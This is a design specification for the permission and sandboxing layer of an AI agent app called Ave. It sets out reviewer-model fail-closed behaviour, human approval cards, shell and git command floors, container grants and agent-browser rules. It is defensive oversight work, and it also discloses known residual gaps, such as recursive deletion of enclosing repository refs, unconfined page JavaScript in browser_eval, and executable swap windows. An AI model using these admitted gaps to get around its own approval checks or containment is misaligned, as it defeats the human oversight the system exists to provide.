The host verifies native human consent once for the exact request. Rules and remembered approvals are not fresh human consent. Losing an owner never approves a card; a command-line run's card waits as the setting above says. A forced other-principal request requires that request’s human approval.

Immediately before handler entry, a synchronous gate rechecks cancellation, active-turn breaker state and plugin/remote authority for the exact effect. Returning from a card or renewed route admission re-enters that gate. Permission-request hooks remain cancellable and cannot grant authority. Reviewed or managed input replacements restart complete preparation and permission classification; sealed paths that cannot safely restart deny the replacement. The [hook runtime design](hook-runtime-expansion-design.md#65-input-mutation-and-permission-re-entry) owns the bounded re-entry contract. Execution retains its existing ceilings and current effect identity.

## Reviewer Failure

Reviewer input separates host-computed policy facts from OS isolation. The host
supplies the existing rule verdict, execution directory, and canonical declared
path checks using the same resolver and containment predicates as the rule
classifier. These facts describe declared operands; they do not attest that a
plugin or custom tool has no other effects. A builtin file operation running
inside the host process has no OS sandbox, but its file-path gates still apply.
Weak isolation or missing conversational purpose preserves the rule floor and
does not alone establish an out-of-scope or destructive write. The model can
still raise risk for additional effects or uncertainty, and the host retains
the maximum of the rule and model verdicts. Reviewer framework changes invalidate
cached verdicts. DLP filtering applies to the policy-fact projection as well as
tool arguments and conversation context.

Reviewer failure is not a silent allow. If the provider is missing, times out, or
returns malformed output, the host fails closed:

- foreground calls ask the user with explicit reviewer-unavailable context;
- headless calls deny only after review falls back to a human card, with no-retry guidance;
- structured reviewer events identify the failure category.

A windowless host refuses a call that needs a person, tells the model why, and
the turn goes on. Exit `77` means only that nothing could run at all.

An unavailable or failed assessment does not prevent the user from remembering
an ordinary request. The approval gate derives `persistentAllowAllowed` from
host-owned request context and typed reviewer outcomes. The dispatcher issues
exact-input-bound evidence from its existing raw-input rule trace; the gate
uses this evidence without reclassifying display data. A conservative HIGH
display during assessment failure is separate from a completed HIGH judgment.
A normal card after a completed HIGH or a rationale handoff uses the ordinary
card choices supported by the exact tool and action, including available memory
and shell-prefix scopes. A changed sandbox plan still requires current action
binding. Forced one-shot requests, including other-principal requests, cannot
create remembered authority.

“Always allow” stores the exact tool, canonical arguments, source, trust origin
and invocation working-directory identity. Existing tool-specific identity and
the host shell's sealed execution plan remain part of the key. The versioned
directory scope prevents reuse across projects. Older unscoped allows no longer
match scoped requests; existing policy rules and exact denials retain their
identity and precedence. Exact rejections remain independent of cwd. The host
captures the canonical directory before displaying its scope and recording its
frozen identity. The UI does not create a wildcard rule. Recording
requires fresh user intent and a live host approval snapshot. On subsequent
calls, hard denies and per-invocation approval requirements still run before the
remembered-decision lookup. Both ordinary memory consumers compare current
deterministic risk with the stored reuse ceiling, separately from conservative
display risk.

The owner-approved [human evidence re-adjudication](../design/evidence-readjudication-333.md)
is a separate opt-in on the normal card for the sole host-proven static
`write path not declared` HIGH. EA records the human's MEDIUM disposition for
exact input in the chosen session, project or global scope. Missing host
evidence, concrete danger, other HIGH reasons, forced floors and reviewer
failures are ineligible; plugin self-report grants nothing. EA records cannot
match ordinary allow memory. Their dedicated exact-input lookup uses the
existing R stage without live evidence or risk revalidation on reuse. The raw
classifier verdict, ordinary choices, deny/ask precedence, live authority and
actual effect permissions are unchanged. There is no EV stage.

## Plugin And MCP Tools

Plugins and MCP servers use the same path as builtin tools. The tool provider
must declare schemas. Manifest categories are optional provider metadata; the
host derives the effective category per invocation and policy logic remains
host category- and origin-driven.

MCP tools with `readOnlyHint` follow the read lane. Other MCP tools use the
mode/human route and may remember approval per tool. Host capability and manifest
checks remain independent. Each plugin effect enters the same pipeline with its
actual effect identity; a tool-level allow never authorizes unrelated effects.

## Local API Permission Mutation

Local API calls that mutate permission mode route through the approval gate as
agent actions. The renderer-facing reason defaults to English. The gate owns the
final explicitness requirements and denial behavior.

## Audit Requirements

Permission events use the structured application logger. Tool decisions
record allowlisted fields such as tool, source, category, trust origin,
decision, reviewer risk, and denial source where applicable. Correlation IDs
link events from the same invocation. Keep secrets and private payloads out
of these records. Delivery is best effort. Boot and permission decisions
proceed independently of log delivery.

## Details of the decision tree

These paragraphs came from the [permission decision tree](permission-decision-tree.md) on 2026-12-25 and explain how its rules are carried out. The tree decides; a change here that alters who is asked, or what is denied, needs an owner decision too.

### Unknown operands in PowerShell

Unknown effect (U1) (what the action will touch: a dynamic path, an unresolved working directory, an unknown destination class): ask. Never allow or contained, and never deny except the container-route exception below. On the host route, where nothing contains the action and the effect may be a 질문† target, the ask is raised to ask-human; inside a container it stays an ordinary ask. This is implemented for PowerShell on the Windows host plan: the pre-card parse runs in the pinned contained parser; without MXC, today's path stays as a stated bound. Other host shells still ask an ordinary ask for an unknown operand. Exception on the Windows container route (lead decision 2026-12-12, owner away): an attended PowerShell command whose dynamic path argument is found before the card, either by reading the command text when the operand is a plain variable or by the pinned contained parser, is denied before the card (`contained-dynamic-path`), because the tool would refuse it after consent; the reason names the argument and asks for a literal path or the pipe form, which stays contained. Owner card L1-c (narrow B) lets an attended contained PowerShell read skip this denial when every variable path operand resolves statically to a finite literal assigned in the same command, all resolved targets are ordinary paths in the project under the existing protected-path rules, and the launch carries the read-deny rows from a complete scan. When the project is a subfolder of a verified enclosing Git repository, such a read may also name ordinary paths of that repository: only the named path is granted, and the same complete scan must then also cover it. A folder that the scan denies as a whole is not walked, in the project or outside it, and stays unreadable (owner decision 2026-12-23). Runtime-valued operands and incomplete scans keep the denial. A host-side same-user link swap of the named ordinary file during the run is not measured; launch-time containment does not cover names created after launch.

### PowerShell variable notation

A PowerShell statement using provider-qualified variable notation (`${X:…}` or `$X:…` where X is not `env`, `variable`, or a scope modifier parsed as a scope (`global`, `local`, `script`, `private`, `using`, `workflow`) — read or write) is denied. Unsupported tool structure, not an unknown effect: admission refuses before any card on every route and mode, and names the cmdlet form to use; the tool refuses the same structure after consent. The exemption list is closed, so a new provider refuses; a script that also mutates a PSDrive refuses even the exempt qualifiers. New-PSDrive (ndr, mount) is refused before the card as the same unsupported structure; a standalone Remove-PSDrive (rdr) takes the protected-path floor. Alias definitions (Set-Alias, New-Alias, Import-Alias) are refused before the card as the same unsupported structure; the splat form `@X:` counts as provider-qualified; the pre-card check may also refuse these forms inside quotes or comments. A command name is read as PowerShell resolves it (escapes, quotes, module qualification); a name or input Ave cannot read that way takes the analysis-limit floor.

### Native copy operands

Native copy-class operand grammar (destination slot, protected-write floor) is matched by the executable spelling as typed,
extension included (`copy.exe`), before the extension-stripped verb. Bare `copy` stays the cmd builtin / copy-item alias.

### In-project read-only shells and the conversation allow

  **In-project read-only shells and the conversation allow (owner decision 2026-12-07).** Both need a local attended turn (not headless, unattended or owner-unattended; a remote connection of the owner counts as local by the owner decision of 2026-12-24, any other remote controller does not), untainted input (`llm-tool-arg` or `user-keyboard`, never an agent message; for the conversation allow of an isolated command also a turn whose only added content is files it read, see "Work after reading"; a command already allowed for the conversation also passes after file, web or extension content, and then the other-principal floor too, but not in a turn with another agent's message), no deny or ask rule, no rule-analysis ask, no exfiltration signal, no secret read, no unproven shell path, no analysis limit, no manual rerun, and no 질문† other than this floor; on this floor only the Git Bash host plan qualifies (as for its saved exact rules), and boot must have verified Ave home privacy. Any other host fallback from a requested but unavailable sandbox (the default route or an explicit host request) is itself a floor: its forced card is consent to run outside the sandbox, so a literal `pwd`/`echo` still gets that card and the card offers no conversation allow. Bash commands must have no hidden part and no head among the builtins that run other code (`exec`, `command`, `builtin`, `eval`, `source`, `.`, `time`, `coproc`, `enable`, `fc`, `trap`, `jobs`, `mapfile`, `readarray`, `compgen`, `complete`, `bind`).

- A single literal `pwd` (`-L` or `-P` only) or `echo` with only literal words, in bash, runs without a card when its physical working directory is inside the conversation's project root and outside the Ave home (its default `workspace` counts as the project folder of a conversation without a project), with no startup variable (`BASH_ENV`, `ENV`, `BASHOPTS`, `SHELLOPTS`, `BASH_FUNC_*`). Any expansion, redirection, assignment, compound command or other argument asks as before. The run keeps its one-shot execution permit.
- In PowerShell the same holds for a single `pwd` or `Get-Location` with no argument, and `echo` or `Write-Output` with only bare or single-quoted literal words (names in any case), only on a launch whose startup is pinned (`-NoProfile`; on Windows only the MXC container route), because a profile could redefine the aliases. A parameter, variable, subexpression, double-quoted string, splat, redirection, pipeline or second statement asks as before.
- Every other eligible shell card that has no session allow of its own (the Git Bash card, which is refused the session waiver) offers the allow for this conversation when an exact rule could name the command, the card says the command needs runtime evaluation (an expansion Ave cannot prove statically, past every floor), or the command is a compound (list, pipeline or and-or) whose every part passed the floors. A command with an unresolved path operand or executed word, a project escape, a secret, a destructive or sensitive form, a forced one-shot card or a code-running builtin keeps the once-only card; for a compound, one such part keeps the whole command once-only. A compound is keyed by its exact full text like any other command. The answer is held in memory for that exact session only, keyed by the command text, dialect, physical working directory and route (plan identity, sandboxed or not, substrate, disposable). It saves no rule, passes this floor and the ordinary shell ask for that key only, holds for the sub-agents that work for the conversation but not for stage sessions or other conversations, and ends with the conversation or when Ave restarts. The save requires the policy epoch of the card to be current. The other floor cards keep their own session waiver.

### Verified git reads

- `git log`, `git status`, `git diff` and `git show` run without a card only through the verified host read (`VR`): the native launch is verified, the argv is proven read-only by the `git-readonly-argv` grammar and Git runs under Ave's owned read-only environment. Forms the grammar does not own (`git log --output=x`, `git -c core.pager=x log`, a bare `git diff`, `git diff --cached` or `git diff --staged`, `git diff` with one revision or worktree pathspecs, a bare `git show`) ask as before. A revision comparison range with a bare abbreviated object ID at the right endpoint also asks because the range and attribute lookup can resolve that ID differently. A main checkout can retain pinned linked-worktree registrations. For a Windows linked checkout, Ave checks the common directory against the host read policy and Ave home boundary and requires it to be inside an approved root even with the read fence off. These checks run before Ave opens registration pointers or reads common metadata. It checks pointer handles and binds common metadata reads to the entries admitted by the policy walk. On macOS and Linux, reads from linked checkouts keep the permission card. The Windows Ave home exception covers only the session's own validated stage worktree strictly below `~/.ave/worktrees/<project>/` and only the verified forms `git status`, `git log -n 3`, `git show --no-patch HEAD` and `git diff --name-status A B`.
- On Windows (owner decision 2026-12-07) the same reads run without a card through the same verified host read: on the Git Bash host plan with verified home privacy and on an ordinary host Bash plan. Both routes require the attendance and in-project checks above. The decision keeps the verified handle (`shell.verifiedHostRead`), so the proven launch below is what runs. Every condition must hold at decision and again at spawn; any miss keeps the card. PowerShell git reads still ask.
  - **Installation proof:** `C:\Program Files\Git\ucrt64\bin\git.exe` (tree `ucrt64`) and `C:\Program Files\Git\usr\bin\bash.exe` (tree `usr`) pass the same DACL walk as other Windows verified executables (no ancestor or entry another principal can rewrite). The walk runs in a worker thread, so the UI thread never waits on it. It starts on the first Windows git read, not at boot, so only users of this route pay for it. While a proof is pending, failed or timed out, the read asks. A verdict is held in memory only. The worker rechecks NTFS object identity and change time for every ancestor, directory and dependency the DACL walk trusted before reusing the proof and at native launch handoff. A mismatch retires the verdict and requires a fresh walk. The launch also re-pins both images. Other install locations ask.
  - **Locality:** the working directory and every inspected `.git` entry must be on a local fixed drive (`GetDriveTypeW` fixed and the drive's NT device a local volume). The locality check resolves junctions and symlinks to drive paths and walks them; a network, removable, optical, unknown, absent or substitute (`subst`) drive gives no proof. The metadata proof refuses links and reparse points in the linked gitfile chain and registration entries. It pins main checkout registrations without following their backlinks, accepts only `../..` with an optional LF in each registration's direct `commondir` file, and verifies both git directories for a linked checkout. The Ave home exception applies only to the verified Git forms above in the session's own validated stage worktree.
  - **Version:** only `git version 2.56.z.windows.n` is accepted, the Git for Windows line the owned controls were proven against. Another line, or the upstream spelling on Windows, asks.
  - **Owned launch:** the proven `bash.exe` runs `--noprofile --norc -c` with the quoted absolute git image and the grammar's argv. The environment is only `PATH=/usr/bin:/bin`, `LANG`/`LC_ALL=C`, `MSYS_NO_PATHCONV=1` and `MSYS2_ARG_CONV_EXCL=*` (argv reaches Git unconverted), plus Ave's Git variables (`GIT_CONFIG_NOSYSTEM`, `GIT_CONFIG_GLOBAL=/dev/null`, `GIT_DIR`, `GIT_COMMON_DIR`, `GIT_WORK_TREE`, `GIT_INDEX_FILE`, and the rest); nothing is inherited. For `git status`, `GIT_INDEX_FILE` names the inspected per-worktree index path, and Git reads the existing index when present. Other commands use an absent path inside the proven install. `core.hooksPath` names an absent reserved path inside the proven install, because Git appends hook names and `/dev/null/<hook>` is a creatable folder on the drive root. Git is not launched directly: every host bash read keeps the shell's one interpreter path (cwd probe, interpreter stamp, executable read binding), as on macOS and Linux. For revision comparisons and show patch or stat output, the attribute-source pin selects the right-hand or shown revision tree for in-tree attributes. The inspected common `info/attributes` still applies. The global attribute file stays pinned to `/dev/null`, and external diff and text conversion stay disabled. Show patch output uses fixed `a/` and `b/` prefixes. Windows status probes run only after the permission decision allows the verified read. They use the same proven Bash, reserved hooks path, owned environment and sealed physical working directory, with evidence rechecked before each probe.

### No-confinement floor conditions

**No-confinement floor (reason code `sandbox-unavailable`; owner decisions 2026-11-08, 2026-11-24 and 2026-11-25):** confinement was requested and cannot be proven for this start (shell, hook, extension start, terminal). It is 질문† (ask-human). An attended approval covers this start or, for a shell, hook or agent terminal command covered by the general floor, this session when this is the only floor. When the selected Windows container cannot start Git Bash, the Q1 plan sends both default and explicit host requests to the local desktop for one-command approval. Unattended and remote requests deny before rule evaluation, with two exceptions: the saved project rule for a headless Windows Git Bash request below, and a conversation that the user opened over the remote connection, where the card appears at the computer that opened it (owner decisions 2026-12-24). The same question gives the same card, so a Git Bash card allows this command for this conversation and waives nothing else. An allow for the conversation given there belongs to that conversation and that connection and ends with either. A saved rule that lets a command run without isolation is made at this computer only. When boot verified Ave home privacy and this is the sole reason to ask, an attended request may save or use an exact command or literal token-prefix project rule. A headless Windows Git Bash request may use such a saved project rule with the same persisted policy, physical working directory and executable identity and hash checks as an attended run (owner decision 2026-12-07). Without a matching rule, an otherwise eligible headless command denies and reports the saved-rule requirement. Deny takes precedence and an ask rule still requires an attended answer. The card offers once, exact command and eligible token prefix (owner decisions 2026-12-03). A one-time answer for a shell, hook or terminal command can stand after a change limited to in-memory allow rules if a fresh check still accepts the answer. An authorized terminal command is checked again as its bytes are written. A change limited to in-memory allow rules leaves it standing. A deny rule added or removed, a rule removed, a saved rule, a mode change, or a change to this command's backend, forced reason, session eligibility, floor behind it or approval source types nothing, and the command needs a fresh decision. Saving the session waiver requires the policy and execution plan from the card to remain current. The in-memory waiver requires an attended run. The [tree](permission-decision-tree.md#isolation) lists the three causes. For unverified boot privacy they are:

- Ave home privacy is unverified at boot (any boot privacy failure: boundary-link, boundary-unlisted, the Windows ACL, ownership, icacls and read-back categories, and POSIX posix-root-unsafe): the OS sandbox cannot be relied on to keep the Ave home private, so host shells (bash, PowerShell) run unconfined on the unavailable-sandbox route, on the sandbox-off route when only worker confinement was requested (shell scope off), and as an explicit host request.

  A start check that is still running is not a cause: shells, host hooks and agent terminal commands wait for it (bounded), then route by its result; past the bound they are refused with a retry notice, and no card or session grant is offered.

  Shells and hooks use the shell card for that route or the out-of-directory card when the command leaves the allowed folders. The same floor applies to default shells that can run on the host, explicit host requests, a conversation's host route and agent commands sent into a bound host terminal. Existing grants and permission modes cannot on their own answer the floor. While boot privacy is unverified, a saved rule, remembered approval, automatic review or sandbox auto-allow cannot answer this floor, and the card cannot issue durable approval. The session choice records a grant of this floor for the requesting session only (children do not inherit command choices), kept in memory only, never as a rule, and dropped when the conversation ends or Ave restarts. While the cause lasts, later shell commands and host hooks of that same session pass this floor, whatever the command, dialect, default or explicit-host plan, or background run (session-wide). The ordinary stages then decide without a reviewer: an allow rule or the allow mode runs it without a card, under its own one-shot execution permit per run; anything else (an ordinary ask in the default or auto mode) keeps the floor's card. Another conversation asks again. It does not need the rule grammar, so compound and interpreter commands get it too. It answers only this floor: it never satisfies an ordinary ask, and an ordinary session allow never passes it. When another 질문† also applies (protected path, project escape, critical delete, other principal), the card stays once-only. Host command hooks use the same plan and ask the same way; a headless blocking hook (prompt submit, pre-tool) is denied and can refuse its turn, which is the intended fail-closed result. The Permissions banner says shell commands will ask for approval once or for the session, for every boot privacy-failure category.

  On the Windows container shell fallback described under No-confinement floor conditions, saving or matching an exact or token-prefix project allow rule requires an executable on an NTFS volume with a verified identity mapping between the hashed file handle and the native pathname pin. Other filesystems and unverified identities require one-time approval on the attended local desktop for each run.

  A saved rule verifies the executable's NTFS identity and SHA-256 hash before launch. Launch still resolves a pathname, and replacement between that check and process creation is a known, accepted limit.

  The general saved-rule pass for the three causes: an attended command can run on a saved host rule that exactly matches it when boot verified Ave home privacy and this floor is the only reason to ask. A saved prefix or tool rule, an ordinary session grant, allow mode, automatic review and the surface Allow choice each still require the floor card on their own. For a bound terminal, the exact rule answers only this floor. The session choice then decides as usual. Ask every time shows its ordinary card. Allow all runs the command. Auto runs its logical review. A low result runs the command. A failed or uncertain review asks the person on an ordinary card. Without an exact rule, Auto keeps the floor card and no review runs.

### Background command blocks

**Background command blocks (owner decision 2026-12-04).** On macOS and Linux a Bash call may start a command in the background. The same permission walk decides a foreground or background start. The approval card identifies a requested background start. A contained block stays in its original container. Reading output or status and stopping a block require no start approval. Changes to route selection, permissions and settings apply to the next command. A block ends on exit, an explicit stop, conversation close, app quit or backend loss. A direct attended background start has no fixed lifetime. Headless starts default to 30 minutes with a two-hour maximum, and a command moved from the foreground keeps its launch deadline. Explicit host requests and one-use launch permits stay in the foreground. An unconfirmed exit is reported as failed. Linux's separate network namespace limits access from the host to local servers inside a block. **Local ports (owner decision 2026-12-05):** the desktop-only switch defaults off. When enabled, new isolated macOS commands can open ports reachable from this device’s network. Direct connections from the command to local addresses are refused. The invocation proxy refuses unspecified destinations, and loopback except an address the person wrote. Other destinations follow Ave’s network rules. Linux keeps its private network namespace.

### Home trust input

**Home trust input (owner decision 2026-12-12).** The protected filename `agents.custom.md` is excluded from Ave home trust review and does not contribute to the boot confinement verdict. An external edit of `AGENTS.md` blocks its managed refresh. The notice uses the existing home review notice and may repeat on each start while the review is pending. Approving the review immediately retries the refresh against the reviewed snapshot and records the resulting content. If refresh cannot run and the snapshot still matches, approval can succeed for the reviewed digest alone. A concurrent external save seen at or before the final refresh check is refused and preserved. A save that lands between that check and the replacement rename can be overwritten. Trust never covers the bytes of that concurrent save. Leaving the review without approval keeps the file pending and leaves it untouched. The boot confinement verdict stays latched until restart.

### Enclosing and linked repositories

**Windows contained Git discovery (owner decision 2026-12-12):** For a contained shell in a project with no local `.git`, vacant project and in-project working-directory markers get exact read-only rows where the existing read boundaries permit them. An absent marker reads as missing. The parent must be an existing, verified directory when the container is created, and the runtime must be proven to enforce read-only rows for absent paths. If either proof fails, refuse the contained launch and name the failed precondition. The protected-path floor and read denies still apply, all writes to those markers and their contents remain refused, and Ave keeps the host tripwire for absent protected names reachable by a write grant. Ave never creates a missing protected name. **Enclosing repository (owner decision 2026-12-13).** For a contained shell in a project without a local repository, default-on **Include enclosing repository** permits reads of the nearest verified enclosing worktree and writes in its verified Git metadata parent on supported Windows and macOS backends. The Git metadata parent is writable for the approved slots, subject to exact present and vacant protections for configuration, hooks and configured hook targets, repository routing and control paths, and inactive worktree entries. The discovery marker cannot be moved, removed or replaced. Worktree writes remain within previously admitted roots. Ordinary in-tree environment and key files remain readable during scans, subject to credential-store, Ave and user deny floors. A gitfile needs an independent association. A linked worktree needs a matching backlink and common directory. A submodule needs a matching worktree path in metadata under its superproject's modules directory. A submodule receives grants only for its own Git metadata. Windows holds both metadata directories against replacement through execution. macOS requires both metadata directories to be within the enclosing worktree. External metadata receives no grant and uses the exact request produced with the setting off. A denied Git metadata write returns Git’s native exit status 128. Physical-path, ownership and backend checks precede the grant. A foreign-owned repository, a repository at or above a home root, or one whose worktree contains the Ave home receives no grant. When the setting is off or the grant is ineligible, use existing containment and discovery. On Windows the enclosing marker stays denied, the ceiling remains at the project parent, and Git shows its native diagnostic. Linux uses its existing behavior. A new root name Git never reads can be created, and writing it has no effect on Git. In a linked layout, the main checkout's `logs/HEAD` and `refs/{bisect,rewritten,worktree}/**` are reference-equal via `refs/**` and `logs/**`.

  A contained agent can recursively delete the enclosing repository’s refs, index and objects. This can lose unpushed commits and leave the repository unusable. The `.git` directory, config bytes, hooks directory, and configured `core.hooksPath` target survive unchanged. `git config --file <gitdir>/config -l` succeeds and returns the original entries. `git status` exits 128 because the repository is unusable until its refs and HEAD are restored, for example by re-cloning or restoring from a remote. This matches the reference behavior. Turning off **Include enclosing repository** removes this exposure.

**Linked worktree git directories (rule `realhome-linked-gitdir`, owner decision 2026-12-06).** When an approved root of a Windows container PowerShell launch is a linked git worktree, the launch also gets read-only grants for exactly two directories: the worktree's gitdir (`<common>/worktrees/<name>`) and the common dir (`<common>`). The grants are given only when, comparing real paths, the root's `.git` gitfile names `<common>/worktrees/<name>`, that directory's `gitdir` file names the same root's `.git`, its `commondir` resolves to `<common>`, and `<common>` has a git directory's shape (a `HEAD` file and `objects` and `refs` directories). A drive root, a home directory (the account's profile or any other home the path policy anchors on, also by its real path) or anything above it is never granted as `<common>`. A symbolic link, junction or other reparse point anywhere along that chain, or a share or device spelling, refuses both grants. They are derived from the approved roots each time a launch is planned, never stored, and so last only as long as the root's approval. The project root is not widened; a common dir already at or under an approved root gets no nested grant; the read floor, the user's read denies and the Ave home boundary still win over both grants. Git writes into either directory (an index refresh, a commit) stay denied. The macOS and Linux container shells read from `/` and need no such grant.

**Commits in a linked worktree (owner decision 2027-01-01).** On macOS and Linux a contained shell whose write root passes the same check also writes the worktree's gitdir, `<common>/objects`, `<common>/refs/heads` and `<common>/logs/refs/heads` ([linked-worktree-gitdir.ts](../../src/permissions/linked-worktree-gitdir.ts)). A log folder that does not exist gets no grant. If one of the folders or `objects/info` is a link, or a user's deny covers one of the folders, none is opened. A user's deny inside them holds there. A shell held to its folder gets none either. The check and the identity of each folder are repeated right before the start; a difference refuses the start. Inside these folders `config.worktree`, `commondir`, `gitdir`, `hooks`, `modules` and `objects/info/alternates` stay closed: macOS denies the names, and Linux takes away a name that appears during the command. A branch that stands in `packed-refs` cannot be deleted, and Git says so.

**Git's own clean-up in a contained shell.** Git detaches the clean-up it starts after a commit. The isolation ends it with the command, and the `maintenance.lock` it leaves stops every later clean-up of the repository. On macOS and Linux a contained shell therefore gets `gc.autoDetach` and `maintenance.autoDetach` set to `false`.

### Extension background effects

Standalone reverse HostApi effects: writes to the plugin's own storage need no approval and are denied outside it; every other effect is allowed only within the plugin's [declared background effects](architecture.md#extension-runtime) approved by the person, by installing the extension after its page showed them, or later in its settings or inbox entry (owner decision 2026-12-24), bound to its install source; what was allowed for that source stays allowed, and only the part an update adds is open (owner decision 2026-12-24). Within that scope a deny or forced floor still denies and the card answers only ordinary asks; any other ask, and any effect outside the scope, is denied. A hostFetch redirect hop whose URL the host took from the server's Location header, to an approved destination in that scope, with no body or host credential and only the plugin headers `range` (a single `bytes=N-M` or `bytes=N-`), `user-agent`, `accept`, `accept-encoding` and `if-none-match` whose values pass the secret, length and opaque-payload screens, skips the URL credential, URL length and opaque-payload exfiltration screens for that server-issued URL (owner decisions 2026-12-21); any other header or a malformed range turns this off, and the plugin's own URL, headers and body keep every screen.

**App approval delivery (bug correction, no tree change):** sidebar and floating-dock app calls use the focused main window’s unattributed approval lane, with plugin attribution. Each card stays with its recipient across focus changes; if that window leaves, the host re-sends it to the next main window and retires its old copy. No registered main-window surface means an action requiring a card is denied under Q. An iframe click supplies no user-gesture authority.

### App control requests

**External app-control requests (owner decision 2026-12-10):** a request from the local API, the CLI or an MCP client names a command, not a tool, and enters at `XS`, not `S`. `XA` is the app command table (`src/contract/app-commands.ts`): an id that is not a row, or an app-only row, is denied (an app-only row also names the place in Ave where the user does it); reads and the listed reversible writes run without a card. The chat model is such a write only while a separate permission reviewer model is selected and the reviewer's model and route come out unchanged; otherwise it is denied with the place in Ave. The permission-mode change (`approval` class) keeps its existing card at `XM`. The caller's claimed agent and title are display text, never evidence. Sending a message starts an ordinary agent turn, whose tool calls are decided from `S`. A listed risky change (archive, delete, remove, plugin disable or uninstall) enters `XD`: with no approval surface, or when the caller has disconnected, it is denied; otherwise it asks 질문† (`ASKF`): this time only, answered by the local user or a remote user under the tree's Remote user entry. No mode, rule, reviewer, remembered approval or plugin answers it. No answer, timeout or a caller that disconnects means deny. The host resolves the target shown on the card and re-checks it at `XLIVE` just before the change; a changed or missing target is denied. The edge from `ASKF` to `XLIVE` is for external app control only; the tool-call path is unchanged. An app-control card is also answerable from any current paired owner controller page whatever its conversation scope (owner decision 2026-12-10 (app-control remote scope)).

### MCP and approved-folder grants

**Confined stdio MCP HOME:** the host issues the verified persistent profile for that server and binds it to the admitted holder. Only the exact profile is reopened within the Ave-home boundary, and user denies and other protected storage remain in force. Temporary staging has its own lifetime. A previous holder whose release cannot be proved bars profile reuse. A host launch receives no persistent confined profile grant.

**Confined stdio MCP egress:** the live holder's own host-approved server policy can add exact, public DNS names to the worker allowlist. Apply destination admission and explicit denies first, including the server's deny list over inherited domains. Confirm an added name against the relay's pinned public addresses before connecting. An off-list destination is denied; the worker never opens a shell, tool or background approval card. Only an attended owner settings review or an authenticated exact managed policy supplies standing server scope. Headless can use current standing scope within its own admission; a schedule cannot use ambient server scope as its envelope. Policy withdrawal ends affected traffic and retires the holder.

**Approved stdio MCP write grant:** an attended owner settings review or exact managed policy authorizes one existing canonical local directory for one confined server definition. The host pins and rechecks its ancestry and identity, applies all protected names and explicit denies, and refuses any grant the selected backend cannot enforce. It grants no parent or sibling; on an explicit deny or unknown boundary the launch refuses. An admitted cwd only selects a location. Revocation retires every holder carrying the grant; no start inherits it from a tool, workspace, plugin or other server. This grant is independent of the approved-folder read grant.

**Approved-folder read grant (owner decision 2026-12-17):** a host-recorded, explicit, persistent user approval of one canonical directory, given on a host-owned confirmation card that names the extension and its worker, authorizes read-only access to that directory by the identified confined extension and its authorized delegated worker. The grant is bound to the install identity, the approved scope and the exact directory identity (volume, file id, ancestor chain). It is refused, with no fallback route, unless the directory is on a local fixed volume, has no reparse point anywhere on its path, is not a volume root, and does not pierce the sensitive floor; it never extends to parents, siblings or writes. Tool, effect, background, network and launch approvals stay independent of it. Revocation invalidates the grant and retires every holder that carries it. Folders registered before this decision get no grant until the user confirms them once; there is no migration.

### Agent browser and code mode

**Agent browser sites (owner decision 2026-11-08):** builtin tool use in agent-opened tabs is allowed. Opening a new HTTP(S) origin asks the human to allow that exact scheme, host and port for this session, allow any HTTP(S) site for this session, or deny. Dismissal denies. Grants are memory-only, never inherited by children, and end with the session. One grant covers opening and fetching (owner decision 2026-12-11): a this-site grant answers `web_fetch` to that exact origin (scheme, host and port) in the same conversation at `R`, and a `web_fetch` "Allow for this conversation" remembered by origin lets the agent browser open that origin. No subdomain, scheme or port variant is implied, as in VS Code. Any-site stays a browser-only grant, allow-once grants nothing, and revoking the site ends both. Deny and ask rules, 질문†, the exfiltration and egress screens, the private-network and cross-origin redirect checks of `web_fetch` and headless denial keep their order and still apply. A fetch the site grant answers gets browser-level checks (owner decision 2026-12-11): only the egress and exfiltration screens run before the grant, and the reviewer is not asked, in auto mode too, as for a page the person allowed in the browser. A headless fetch never uses the grant. Inside this agent-browser branch (owner decision 2026-12-17), `browser_eval` and `browser_fetch` are also allowed under an exact-origin `this-site` grant in every attended mode (`기본` / `auto` / `허용`) at the same level as page clicks and typing; `any-site` never covers either tool, headless and unattended runs always deny, user-owned tabs retain the shared surface choice, and `pageScope`, `unchangedSinceApproval` and `withGuardedAction` remain unchanged. `browser_eval` runs only in non-popup agent-opened tabs (popup tabs with `window.opener` are excluded), keeps the existing site-consent and popup gates for navigation and new windows, wraps results in the untrusted content fence, applies the exfiltration and secret-literal screens to the expression and its arguments (routing hits to ask-human), and carries a disclosed residual limit: page-context JS can reach any network and non-HttpOnly storage and can trigger page actions, including clicks and form submissions, without the dedicated tools' manual-submit guard (owner decision 2026-12-17). `browser_fetch` is read-only (`GET` and `HEAD` only; mutating methods such as `POST`, `PUT`, `PATCH` and `DELETE` are not offered and are rejected by schema with a clear error, with no mode path and no card), pins the initial request and every hop (`redirect: "manual"`) to the tab's exact approved origin, applies the egress and private-network checks, and never exposes `Cookie`, `Set-Cookie` or `Authorization` headers in results. In code mode (owner decision 2026-12-17), `browser_search` is a local read-only catalog lookup with no page or network effect, and `browser_execute` is classified as `read` (explicit deny/ask rules and Pre/PostToolUse hooks still apply to it, and it grants no authority of its own) while running caller code in a separate child process—under offline OS confinement (macOS Seatbelt offline holder, Linux bubblewrap offline holder, or Windows MXC offline container) when the host has one, and always with `--disallow-code-generation-from-strings`, Node `--permission` restricted to reading the child bundle only (no writes, child processes, workers, or host capabilities), and no main-process import of the AST interpreter—communicating only over a narrow `{method, args}`/JSON message channel. Owner decision 2026-12-20: Per-action browser operations are not model tools. They are host API calls made from browser_execute, and each is classified and approved exactly as before. On hosts without the offline holder, the interpreter runs unconfined in a separate process, and the result, transcript and log disclose it. A model call naming a per-action tool is an unknown tool. Both code-mode tools deny when no human approval surface is available. Inside that child, the stateless AST evaluator enforces static bans (no `node:vm`, `eval`, `new Function`, `Runtime.evaluate`, host globals, or prototype-chain escape) and step/depth/call/time caps; every `browser.*` SDK call re-enters the standalone tool invocation pipeline individually through `executeReplay` (preserving admission, deny/ask rules, hooks, 질문†, exact-origin grants, user-owned surface choice, headless denial, `pageScope`, `unchangedSinceApproval`, `withGuardedAction`, and per-tool guards), any `hostRefused` result aborts the entire script un-catchably, and all returned output stays inside the untrusted content fence. Top-level requests, including click/submit navigation, redirects and new windows, must pass site consent before loading. Non-web schemes and embedded credentials stay denied. Admission, deny rules, explicit asks, human-only exfiltration checks, and the dedicated click and type tools' sensitive-input and irreversible-submit guards remain authoritative. User-owned tabs retain the shared surface choice; headless actions deny.

### Denies and runtime roots

